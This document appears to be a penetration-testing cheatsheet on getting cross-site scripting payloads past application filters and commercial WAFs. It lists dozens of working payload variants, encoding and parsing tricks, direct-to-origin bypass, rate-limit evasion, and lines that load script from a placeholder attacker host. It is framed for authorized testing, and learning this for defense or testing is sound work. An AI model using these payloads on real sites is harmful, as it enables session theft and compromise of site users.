# WAF & Filter Bypass

Two distinct defenses to defeat, often together:
1. **Application filters** — the app's own blacklist/regex/sanitizer on input/output.
2. **WAF** — a network layer (Cloudflare, Akamai, Imperva, AWS WAF, F5, ModSecurity/
   CRS) matching request bytes against signatures.

> Many public "bypass" payloads are dated — WAF rules change constantly. Treat every
> listed trick as a *hypothesis to test on an authorized target*, not a guarantee.
> Fingerprint, then iterate. Sources below are community cheatsheets, not vendor
> advisories: [Bypassing WAFs in 2025](https://medium.com/@gasmask/bypassing-wafs-in-2025-new-techniques-and-evasion-tactics-fdb3508e6b46),
> [WAF bypass cheatsheet](https://github.com/aw-junaid/bug-bounty/blob/main/resources/cheatsheets/WAFs.md),
> [Obfuscation techniques](https://github.com/botesjuan/Obfuscating-Techniques-WAF-Bypass),
> [LazyHackers: encoding & HPP](https://lazyhackers.in/article/waf-bypass-encoding-parameter-pollution-evasion).

---

## Step 0 — Fingerprint the defense

- **Which WAF?** `wafw00f ‹url›`. Look at `Server`, `cf-ray` (Cloudflare), `x-akamai*`,
  `x-iinfo`/`incap` (Imperva), `x-amzn` + 403 JSON (AWS WAF), ModSecurity `406/501`.
- **What triggers the block?** Binary-search your payload: send halves, see which half
  gets the 403/challenge. Isolate the exact token the WAF keys on (`script`,
  `onerror`, `javascript:`, `(`, `alert`).
- **App filter or WAF?** WAF usually returns a generic block page / 403 / challenge
  *before* the app responds; an app filter returns a normal 200 with your payload
  stripped/encoded. Different fix for each.
- **Learn the transformation.** Does the app lowercase, strip tags once, decode once,
  HTML-encode only some chars? Probe one metachar at a time (see
  `02-contexts-and-breakouts.md`).

---

## Application-filter bypasses

### Blacklisted tag/keyword
- **Case variation:** `<ScRiPt>`, `<SvG OnLoAd=...>`.
- **Alternate tags/handlers:** if `script` is banned, use `<svg onload>`, `<img
  onerror>`, `<details ontoggle>`, `<marquee onstart>` (`03` §B).
- **Broken/novel tags the parser fixes up:** `<svg/onload=...>`, `<svg//onload=...>`,
  `<img src=x onerror=... //>`.
- **Keyword splitting via quirks:** `<scr<script>ipt>` — a naive "strip `<script>`
  once" leaves `<script>` behind after removal. Also `<scri\x00pt>`.

### "Strip once" regressions
If the filter removes a match **once**, nest it:
```
<scrscriptipt>   →(strip "script")→   <script>
javajavascriptscript:   →   javascript:
on<x>error   depending on logic
```

### Blacklisted characters
- **`(` `)` filtered:** parenthesis-less execution — `onerror=alert;throw 1`, tagged
  templates `` alert`1` ``, `setTimeout` with backticks (`03` §C).
- **Quotes filtered:** unquoted attributes + `String.fromCharCode`/backticks; use
  `location.hash`/`name` to carry quoted data.
- **Spaces filtered:** `/`, tab, newline, formfeed as separators — `<svg/onload=...>`,
  `<img/src=x/onerror=...>`.
- **`=` filtered in attributes:** some contexts accept no-`=` boolean-ish parsing;
  else switch vector.

### Encoding the filter doesn't normalize
- **HTML entities** in attribute/handler values (`&#x61;lert`, `&#97;lert`, no-semicolon
  `&#97`): `03` §D1/D12.
- **JS unicode/hex escapes** inside script (`alert`, `\x61lert`): `03` §D3/D4.
- **Double / mixed URL-encoding** when layers decode a different number of times:
  `03` §D2.
- **Named entities** for structural chars (`&colon; &lpar; &rpar; &NewLine; &Tab;`):
  `03` §D5.

### Length-limited fields
- Short vectors: `<svg onload=alert(1)>` (20 chars), `<svg/onload=alert`` `1``>`.
- Split across fields and reassemble, or load external code: `<script
  src=//‹YOUR-HOST›></script>` or `<svg onload=import('//x')>` — moves the long part
  off-field.
- `eval(name)` + set `window.name` in the opener: payload field only needs
  `eval(name)`.

---

## WAF (network-layer) bypasses

### Parsing / normalization differences
- **Request smuggling / multiple decodings:** WAF decodes once, origin decodes twice
  → double-encode (`03` §D2). WAF sees `%253C`, origin sees `<`.
- **Parameter pollution (HPP):** split the payload across duplicate params
  (`?x=<svg&x=onload=alert(1)>`); the WAF inspects each value, the app concatenates.
  Effectiveness varies by stack — test.
- **Body/content-type confusion:** send as `multipart/form-data`, JSON, or XML where
  the WAF's parser differs from the app's; nest payloads in deep JSON the regex engine
  under-inspects.
- **Charset switch:** declare an unusual `charset` so the WAF and browser decode bytes
  differently (UTF-7/ISO-2022-JP; `03` §D11/G5).

### Placement
- **Alternate injection points the WAF watches less:** headers (`Referer`,
  `User-Agent`, `X-Forwarded-*`), cookies, JSON keys, multipart filenames, trailing
  path segments. (`03` §G2/G3.)
- **Origin direct-connect:** if the real origin IP is exposed (CT logs, DNS history,
  SSRF, misconfig), connect past the CDN/WAF entirely — then no network filtering
  applies. (Recon-dependent; stay in scope.)

### Payload obfuscation the signature misses
- **Comment/whitespace insertion** inside JS and tags (`03` §D7/D9).
- **Dynamic construction:** `Function('ale'+'rt(1)')()`, `window['al'+'ert'](1)`,
  `top[atob('YWxlcnQ=')](1)` (`03` §C6/C9/C10).
- **Rare sinks the signature DB lacks:** newer event handlers
  (`onpointerrawupdate`, `onsecuritypolicyviolation`), foreign-content handlers
  (`<svg><animate onbegin>`), `onbeforetoggle`.
- **Scheme obfuscation:** `java&Tab;script:`, `java\tscript:`, `&#106;avascript:`
  (`03` §D5/D10/D12).

### Behavioral / rate controls
- Commercial WAFs also do bot/rate scoring. Keep probing low-and-slow, reuse a
  realistic browser fingerprint, and avoid bursts that trip challenge pages — they
  mask whether your *payload* or your *traffic pattern* was blocked.

---

## A practical bypass ladder (run top to bottom)

1. Baseline payload → blocked? Identify the exact trigger token (binary search).
2. Swap the tag/handler for a rarer one (§B of the catalog).
3. Change case + add `/`/tab/newline separators.
4. Encode the trigger char (HTML entity → JS `\u`/`\x` → double-URL).
5. Remove the triggered keyword via dynamic construction (`Function`, bracket access,
   `atob`).
6. Move the injection to a less-watched location (header/cookie/JSON/multipart).
7. Change transport/charset/content-type to desync WAF vs app parsing.
8. If an origin IP is in scope and known, try direct-to-origin.
9. Re-fingerprint — maybe it's the app filter, not the WAF; fix your mental model.

Keep a notebook of *exactly which transformation got through* — that's the reusable
intelligence, and it's what goes in the report's "bypass" section.
